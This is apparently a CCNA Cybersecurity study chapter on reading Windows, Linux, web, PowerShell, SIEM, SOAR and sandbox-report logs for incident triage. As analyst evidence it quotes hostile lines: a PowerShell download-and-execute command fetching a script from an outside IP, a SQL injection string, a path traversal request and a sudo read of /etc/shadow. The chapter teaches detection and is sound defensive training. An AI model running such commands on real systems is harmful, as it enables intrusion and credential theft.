Most of a SOC analyst's evidence arrives as text: an operating system event, a web server line, a command history, a SIEM alert, a SOAR playbook record, or the report a sandbox produces after running a suspicious file. CCNA Cybersecurity items show a short extract of one of these and ask what happened, which field proves it, or which indicator to act on. This chapter gives a reading method, the common log formats, and the parts of a malware analysis report: hashes, URLs, and system, event and network activity.

<!-- section: log-reading-method | objectives: 3.5.1 -->
## A method for reading logs

Whatever the format, read every entry for the same five elements:

| Element | Fields to look for |
| --- | --- |
| When | Time stamp and its time zone (UTC or local); sequence and intervals between events |
| Who | Account name, SID or UID, source IP address, hostname |
| What | Event ID, action or method, command line, URL, rule name |
| Where | Destination host, port, file path, registry key, application |
| Outcome | Success or failure, status code, allowed or blocked, quarantined or not |

Then correlate: events about the same activity share keys, such as a logon ID between Windows events, a process ID between a process creation and its network connection, a session ID in a web application, or the 5-tuple and time between a firewall log and a NetFlow record. Finally compare with the baseline: an administrator logon at 03:00 from another country, or a server that never browses the web suddenly downloading a file, is abnormal even if each event is technically valid.

> **Exam trap.** Check the time zone before correlating. A firewall logging in UTC and a server logging in local time can make the effect appear before the cause; normalizing time stamps is one of the things a SIEM does.

<!-- section: os-logs | objectives: 3.5.1 -->
## Operating system logs

Windows Security log, a password-guessing sequence:

```text
14:20:01  4625  Account: administrator  LogonType: 3  Source: 203.0.113.50  Status: 0xC000006D
14:20:02  4625  Account: administrator  LogonType: 3  Source: 203.0.113.50  Status: 0xC000006D
   ... 412 similar events in 6 minutes ...
14:26:40  4624  Account: administrator  LogonType: 3  Source: 203.0.113.50
14:27:15  4720  A user account was created: svc_backup2   Subject: administrator
```

Many failures (4625) from one internet address, then a success (4624) for the same account, then an account creation (4720): a brute-force attack that succeeded, followed by persistence. The response starts with the compromised administrator account and the new account.

Linux authentication log (`/var/log/auth.log`):

```text
Dec  8 09:12:44 web01 sshd[2231]: Failed password for invalid user oracle from 198.51.100.77 port 51544 ssh2
Dec  8 09:12:46 web01 sshd[2233]: Failed password for root from 198.51.100.77 port 51560 ssh2
Dec  8 09:40:02 web01 sshd[2410]: Accepted publickey for deploy from 10.0.5.20 port 40112 ssh2
Dec  8 09:41:17 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
```

"invalid user" means the account does not exist (username guessing); "Failed password for root" is a guess on an existing account. The later key-based logon from an internal address is normal on its own, but the `sudo` line shows the `deploy` account reading the password hash file as root, which a deployment account has no reason to do.

<!-- section: application-cli-logs | objectives: 3.5.1 -->
## Application and command-line logs

Web servers record each request; the Apache combined log format gives client address, identity, user, time, request line, status code, response size, referrer and user agent:

```text
203.0.113.14 - - [08/Dec/2026:10:15:32 +0000] "GET /products.php?id=1%27%20OR%20%271%27%3D%271 HTTP/1.1" 200 48211 "-" "python-requests/2.31"
203.0.113.14 - - [08/Dec/2026:10:15:40 +0000] "GET /../../../../etc/passwd HTTP/1.1" 404 196 "-" "python-requests/2.31"
```

Decoded, the first query string is `id=1' OR '1'='1`, a SQL injection attempt; the **200** status and a response much larger than usual suggest it returned data. The second is a directory traversal attempt that failed (404). The status code is the outcome field: 2xx success, 3xx redirection, 4xx client error (403 forbidden, 404 not found), 5xx server error (a 500 after an injection attempt can reveal a broken query).

Command-line activity is logged in several places:

| Source | What it records |
| --- | --- |
| Windows event 4688 (with command-line auditing) | Every new process with its parent and command line |
| PowerShell Operational log, event 4104 (script block logging) | The content of every script block PowerShell processes: the code it actually runs, after decoding |
| Sysmon (Sysinternals) event 1 | Process creation with command line, hashes and parent |
| Linux shell history (`~/.bash_history`) | Commands typed in interactive shells; easy for an attacker to clear |
| Linux `auditd` | System calls and executions according to audit rules |

```text
4104  ScriptBlockText: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')
```

Download-and-execute in memory (`IEX` runs the downloaded string): a fileless technique that only script block logging or a network log will show. An `-EncodedCommand` (`-enc`) argument in 4688 holds Base64 of UTF-16LE text; event 4104 records the script block that PowerShell processed, so the script appears there as readable code.

> **Exam trap.** An HTTP 200 response to an attack request does not prove that the attack worked, and a 404 proves it did not reach a resource; read the size and what follows. And an empty `.bash_history` on a server with interactive users is itself suspicious.

<!-- section: siem-soar-logs | objectives: 3.5.1 -->
## SIEM and SOAR records

A **SIEM** collects, normalizes and correlates logs from many sources; its alert is built from several events, so read which rule fired and which events it groups.

```text
Rule: Brute force followed by successful logon   Severity: High   Events: 413
Source: 203.0.113.50   Target: FS01 (account administrator)   First: 14:20:01Z  Last: 14:26:40Z
Contributing: 412 x Windows 4625, 1 x Windows 4624, Firewall: allowed tcp/445
```

A **SOAR** platform runs playbooks: enrichment, decisions and automated actions. Its record tells the analyst what was already done and what still needs a human.

```json
{
  "playbook": "phishing-triage",
  "incident": "INC-20431",
  "steps": [
    {"name": "extract_iocs", "status": "success", "result": "url=hxxp://login.example[.]net/verify"},
    {"name": "reputation_lookup", "status": "success", "result": "malicious, 4 of 5 sources"},
    {"name": "block_url_proxy", "status": "success"},
    {"name": "search_mailboxes", "status": "success", "result": "37 recipients, 3 clicked"},
    {"name": "reset_passwords", "status": "failed", "result": "approval required"}
  ]
}
```

The URL is blocked and the scope is known (37 recipients, 3 clicks), but the password resets for the users who clicked did not run: that is the analyst's next action.

> **Exam tip.** SIEM = collect, correlate, alert. SOAR = orchestrate and automate the response with playbooks. A question showing a playbook step status is a SOAR log; one showing a correlation rule with contributing events is a SIEM alert.

<!-- section: sandbox-reports | objectives: 3.6.1, 3.6.2, 3.6.3 -->
## Sandbox and detonation chamber reports

A **sandbox** (detonation chamber) runs a suspicious file or URL in an isolated, instrumented virtual machine and records everything it does. **Static analysis** examines the file without running it (type, strings, embedded macros, signatures); **dynamic analysis** watches its behaviour. Cisco Secure Malware Analytics (formerly Threat Grid) combines both with threat intelligence, and its Glovebox lets an analyst interact with a running sample.

A typical report has a verdict or score, behavioural indicators, and sections for hashes, processes, files, registry and network activity:

```text
Sample: invoice_8841.docm (Office document, macro-enabled)   Run: Windows 10 x64, 300 s
SHA-256: 72f6982c73187732d771022e55b58d61a88ec25a8e35f794fb44434ee186d5f1
Score: 95/100
Indicators: [high] Office document launched PowerShell  [high] Run key modified
            [medium] Executable dropped in user profile
Processes: WINWORD.EXE (1544) -> powershell.exe (2380) -nop -w hidden -enc JABjAD0A...
           powershell.exe (2380) -> upd.exe (3112)
Files:     created C:\Users\admin\AppData\Roaming\upd\upd.exe
           SHA-256 e41765dc337a77c1c63dd737dcb8c625ea41dae05f8777d6ee3f49b1bd86277f
Registry:  HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater = ...\upd\upd.exe
DNS:       cdn-update.example.net -> 198.51.100.23
HTTP:      GET http://cdn-update.example.net/a/upd.bin  200  application/octet-stream
TCP:       10.0.2.15:49712 -> 198.51.100.23:443, repeated every 60 s
```

Read it as a story: a macro document starts hidden, encoded PowerShell, which downloads and drops an executable, makes it persistent with a Run key, and the executable beacons to its server. Limits to keep in mind: malware can detect a virtual machine, wait longer than the run time, or need user interaction or a specific OS version, so a clean report is **not** proof that a file is safe.

<!-- section: report-hashes | objectives: 3.6.1 -->
## Hashes in a report

| Algorithm | Length | Use today |
| --- | --- | --- |
| MD5 | 128 bits, 32 hex characters | Still listed for lookups; collisions are practical |
| SHA-1 | 160 bits, 40 hex characters | Still listed for lookups; collisions demonstrated |
| SHA-256 | 256 bits, 64 hex characters | The standard identifier of a sample |

A report gives the hash of the **submitted sample** and of every **dropped or downloaded file**; each is an IOC to search for across endpoints and to submit for reputation. Changing one byte changes the hash completely, so a hash identifies one exact file: a new build of the same malware evades a hash block list.

```bash
sha256sum invoice_8841.docm
```

```powershell
Get-FileHash .\invoice_8841.docm -Algorithm SHA256
```

> **Exam trap.** The sample's hash and the dropped file's hash are different IOCs: blocking only the document's hash does not stop the payload already dropped on a host. A SHA-256 match identifies identical content, but two files with different hashes can still be variants of the same malware.

<!-- section: report-urls | objectives: 3.6.2 -->
## URLs in a report

A report lists the URLs embedded in the sample and those it contacted. For each one, note the scheme, host, port, path and query, and whether it served a payload (a download of an executable or script) or looks like command and control (repeated requests, encoded parameters). Warning signs: an IP address instead of a domain, a newly registered or look-alike domain, a non-standard port, a file download with a misleading extension (`upd.bin` that is a PE executable).

Reports and tickets often **defang** indicators so that nobody clicks them by accident: `hxxp://cdn-update[.]example[.]net/a/upd.bin`. Re-fang them only in tools that need the real value (a proxy block list).

> **Exam trap.** Not every connection in a report belongs to the sample: the analysis VM's operating system makes its own update, time and certificate revocation requests. Indicators come from the sample's processes, not from all traffic seen during the run.

<!-- section: report-systems-network | objectives: 3.6.3 -->
## Systems, events and networking in a report

| Report section | What to extract | Why |
| --- | --- | --- |
| Environment | OS version, applications, run time | A sample may only run on some versions; explains a quiet run |
| Process tree | Parent-child chain, command lines | The behaviour (IOA): macro to script to payload |
| File activity | Files created, modified, deleted, with hashes | Dropped payloads, ransom notes, mass encryption |
| Registry activity | Keys and values written | Persistence (Run keys, services), security settings changed |
| Other system events | Mutexes, services, scheduled tasks, injected processes | Host IOCs and persistence |
| DNS | Names queried and answers | Domains to block; many NXDOMAIN answers suggest a DGA |
| HTTP and TCP/UDP | Destinations, methods, intervals, IDS signatures matched | Payload download, C2 beaconing, exfiltration |
| Indicators and score | Behaviours with severity and confidence | Triage priority |

From the example: block `cdn-update.example.net` and 198.51.100.23 at the proxy and firewall, search endpoints for both SHA-256 values and the `Updater` Run value, look in proxy and DNS logs for other hosts that contacted the domain, and isolate any match.

> **Exam tip.** A sandbox report feeds both kinds of indicators: hashes, domains, URLs and registry keys are IOCs to hunt for; the process chain is the IOA to build a behavioural detection on.

<!-- section: key-points -->
## Key points

- Read every log for when, who, what, where and outcome; correlate on shared keys and normalized time; compare with the baseline.
- Windows: many 4625 then 4624 = successful guessing; 4720 after it = persistence. Linux `auth.log`: "invalid user" = non-existent account; `sudo` lines show commands run as root.
- Web logs: the status code is the outcome (2xx success, 4xx client error, 5xx server error); decode the URL before judging.
- PowerShell 4104 shows decoded script blocks; 4688 and Sysmon event 1 show command lines and parents.
- SIEM alert = correlated events; SOAR record = playbook steps and their status, so look for what failed or needs approval.
- Sandbox report: sample and dropped-file hashes (SHA-256, 64 hex), URLs and domains contacted by the sample, process tree, file, registry and network activity; a clean report is not proof of safety.
